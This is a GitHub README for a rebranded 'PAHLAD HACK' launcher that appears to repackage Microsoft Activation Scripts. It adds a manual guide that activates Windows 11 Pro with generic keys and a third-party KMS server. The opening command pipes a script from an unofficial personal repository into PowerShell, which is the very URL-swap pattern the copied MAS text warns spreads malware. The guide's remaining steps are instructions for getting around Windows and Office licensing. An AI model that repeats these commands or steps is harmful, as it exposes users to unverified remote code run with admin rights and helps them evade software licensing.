<h1 align="center">PAHLAD HACK</h1>

<p align="center">Hacker-style animated launcher with sound, a mini menu, and a PAHLAD-branded MAS activation menu.</p>

## Run

```powershell
irm https://raw.githubusercontent.com/yogeshshah842-123/Microsoft-Activation-Scripts-windows-activate/main/Pahlad-Hack-Activator.ps1 | iex
```

Or download the repo and double-click `PAHLAD-ACTIVATOR.cmd`.

Boot theme audio: user-provided SFX (fronbondi_skegs synth stab, litupsubway computer noise), mixed with ffmpeg.

---

<p align="center"><img src="https://massgrave.dev/img/logo_small.png" alt="MAS Logo"></p>

<h1 align="center">Microsoft  Activation  Scripts (MAS)</h1>

<p align="center">Open-source Windows and Office activator featuring HWID, Ohook, TSforge, and Online KMS activation methods, along with advanced troubleshooting.</p>

<hr>
  
## How to Activate Windows / Office / Extended Security Updates (ESU)?

### Method 1 - PowerShell ❤️

1. Click the **Start Menu**, type `PowerShell`, and open it.

2. Copy and paste the code below and press **Enter.**  
   - For **Windows 8.1, 10 and 11**:
     ```
     irm https://get.activated.win | iex
     ```
	 If the above is blocked (by ISP/DNS), try this (needs updated Windows 10 or 11):  
	 ```
	 iex (curl.exe -s --doh-url https://1.1.1.1/dns-query https://get.activated.win | Out-String)
	 ```
	- **Script not launching? Use the below-listed Method 2.**

3. In the menu that appears, type the number corresponding to one of the **Green** options.

---

### Method 2 - Traditional (Windows Vista and later)

1.   Download the script:
      *   [**MAS_AIO.cmd**](https://dev.azure.com/massgrave/Microsoft-Activation-Scripts/_apis/git/repositories/Microsoft-Activation-Scripts/items?path=/MAS/All-In-One-Version-KL/MAS_AIO.cmd&download=true) (Direct script)
      *   [**MAS_AIO.zip**](https://dev.azure.com/massgrave/Microsoft-Activation-Scripts/_apis/git/repositories/Microsoft-Activation-Scripts/items?$format=zip) (If the direct script is blocked by your browser)
2.   Run the `MAS_AIO.cmd` file.
3.   In the menu that appears, type the number corresponding to one of the **Green** options.

---

> [!TIP]
> - Some ISPs/DNS providers block access to our domains. You can bypass this by enabling [DNS-over-HTTPS (DoH)](https://developers.cloudflare.com/1.1.1.1/encryption/dns-over-https/encrypted-dns-browsers/) in your browser. 
> - **Having trouble**? Visit our [troubleshooting page](https://massgrave.dev/troubleshoot) or raise an issue on [GitHub](https://github.com/massgravel/Microsoft-Activation-Scripts/issues).

> [!NOTE]
>
> - The `irm` command in PowerShell downloads a script from a specified URL, and the `iex` command executes it.
> - Always double-check the URL before executing the command and verify the source is trustworthy when manually downloading files.
> - Be cautious of third parties spreading malware disguised as MAS by altering the URL in the PowerShell command.

---

<div align="center">
	
### Homepage - [https://massgrave.dev/](https://massgrave.dev/)
  
[![1.1]][1]
[![1.2]][2]
[![1.3]][3]
[![1.4]][4]
[![1.5]][5]
[![1.6]][6]
[![1.7]][7]

[1.1]: https://massgrave.dev/img/logo_discord.png (Chat with us without signup)
[1.2]: https://massgrave.dev/img/logo_reddit.png (Reddit)
[1.3]: https://massgrave.dev/img/logo_bluesky.png (Bluesky)
[1.4]: https://massgrave.dev/img/logo_x.png (Twitter)

[1.5]: https://massgrave.dev/img/logo_github.png (GitHub)
[1.6]: https://massgrave.dev/img/logo_azuredevops.png (AzureDevOps)
[1.7]: https://massgrave.dev/img/logo_gitea.png (Self-hosted Git)

[1]: https://discord.gg/j2yFsV5ZVC
[2]: https://www.reddit.com/r/MAS_Activator
[3]: https://bsky.app/profile/massgrave.dev
[4]: https://twitter.com/massgravel
[5]: https://github.com/massgravel/Microsoft-Activation-Scripts
[6]: https://dev.azure.com/massgrave/_git/Microsoft-Activation-Scripts
[7]: https://git.activated.win/Microsoft-Activation-Scripts

---

Latest Version: 3.14  
Release date: 11-Nov-2026


---

# Windows 11 Pro Product Key Activation

Activate Windows 11 Pro using CMD — no third-party tools required.

# Getting Started

Open **Command Prompt as Administrator** by following these steps:

1. Press **Windows key + R** to open the Run dialog.
2. Type `cmd.exe` in the box.
3. Press **Ctrl + Shift + Enter** to run it as Administrator.
4. Click **Yes** when prompted by User Account Control.

You should now see an elevated Command Prompt window.

<img width="1365" height="767" alt="Screenshot 2026-05-15 213242" src="https://github.com/user-attachments/assets/9b079e01-caef-4ed0-8d14-0087e9658fba" />


# Step 1 — Clear Existing License Data

Run the following commands one at a time, clicking **OK** after each prompt:

```
slmgr.vbs /upk
slmgr.vbs /cpky
slmgr.vbs /ckms
```

These commands uninstall the current product key, clear it from the registry, and remove any configured KMS server.

# Step 2 — Check Edition Upgrade Eligibility

Before proceeding, verify that your current Windows edition supports upgrading to Pro:

```
DISM /online /Get-TargetEditions
```

If **Professional** appears in the list, your device is eligible for a free edition upgrade.

# Step 3 — Run the Pro Installer

Copy and paste the following commands into the Command Prompt:

```
sc config LicenseManager start= auto & net start LicenseManager
sc config wuauserv start= auto & net start wuauserv
changepk.exe /productkey VK7JG-NPHTM-C97JM-9MPGT-3V66T
exit
```

Windows will begin the upgrade process and display a progress percentage. This may take a few minutes. 

If an error appears once it reaches 100%, simply click **Exit** — this is expected behavior.

Restart your PC. Windows will install the necessary updates and features during reboot. 

Once complete, go to **Settings → System → About** to confirm that **Windows 11 Pro** is now installed.

> [!IMPORTANT]
> You may notice that Windows is not yet activated and that some settings are restricted. The next step addresses that.

# Step 4 — Activate Windows 11 Pro

Open an elevated Command Prompt again (repeat the steps from the Getting Started section), then run the following commands one at a time:

```
slmgr /ipk W269N-WFGWX-YVC9B-4J6C9-T83GX
slmgr /skms kms8.msguides.com
slmgr /ato
```

Once all three commands complete successfully, Windows 11 Pro will be fully activated. 

You can verify this under **Settings → System → About**.

# Notes

- This guide uses a KMS activation method via `kms8.msguides.com`.
- An active internet connection is required for Step 4.
- If you reinstall Windows, you may need to repeat Step 4.

*If this guide helped you, consider leaving a star on the repository. Thanks for 500+ stars!*